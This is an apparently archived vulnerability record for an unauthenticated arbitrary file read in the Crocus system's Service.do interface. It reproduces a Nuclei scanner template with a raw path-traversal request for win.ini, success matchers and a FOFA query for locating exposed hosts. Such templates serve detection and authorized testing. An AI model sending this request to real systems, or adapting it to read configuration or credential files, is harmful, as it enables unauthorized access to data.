---
title: 'crocus-lfi: Crocus system Service.do - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Crocus system Service do
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/crocus-lfi.yaml
biupoc_url: https://poc.biu.life/ti/5A5hCLT4ApLbcLb2UwoSKwnMd7_fbSBvP5X9HLTQGihLJM_jCys38lFQW4WNDsUelojLc68bDW_xNQabfRBABZOhG5OukNQossIKCmRx
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/crocus-lfi.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
---

# crocus-lfi: Crocus system Service.do - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5A5hCLT4ApLbcLb2UwoSKwnMd7_fbSBvP5X9HLTQGihLJM_jCys38lFQW4WNDsUelojLc68bDW_xNQabfRBABZOhG5OukNQossIKCmRx) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Crocus system Service do
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in the Service.do interface of Ruiming Technology's Crocus system. An unauthenticated remote attacker can use this vulnerability to read important system files (such as database configuration files, system configuration files), database configuration files, etc. This leaves the website in an extremely unsafe state.

## PoC

```yaml
id: crocus-lfi

info:
  name: Crocus system Service.do - Arbitrary File Read
  author: pussycat0x
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in the Service.do interface of Ruiming Technology's Crocus system. An unauthenticated remote attacker can use this vulnerability to read important system files (such as database configuration files, system configuration files), database configuration files, etc. This leaves the website in an extremely unsafe state.
  reference:
    - https://github.com/wy876/POC/blob/main/%E9%94%90%E6%98%8E%E6%8A%80%E6%9C%AFCrocus%E7%B3%BB%E7%BB%9FService.do%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="/ThirdResource/respond/respond.min.js" && title="Crocus"
  tags: crocus,lfi,vuln

http:
  - raw:
      - |
        GET /Service.do?Action=Download&Path=C:/windows/win.ini HTTP/1.1
        Host: {{Hostname}}
        X-Requested-With: XMLHttpRequest

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402204896e25b58fe4831247e61748d7ffed73ed06207462d5614c59ab8d2414ca1b80220055d34f0662154ea567841d5f3a7f8a99ad7857c3e8670668749be447bb1363e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_crocus-lfi-crocus-system-service-do-arbitrary-file-read.yaml`](../../pocs/2025/2025_crocus-lfi-crocus-system-service-do-arbitrary-file-read.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/crocus-lfi.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
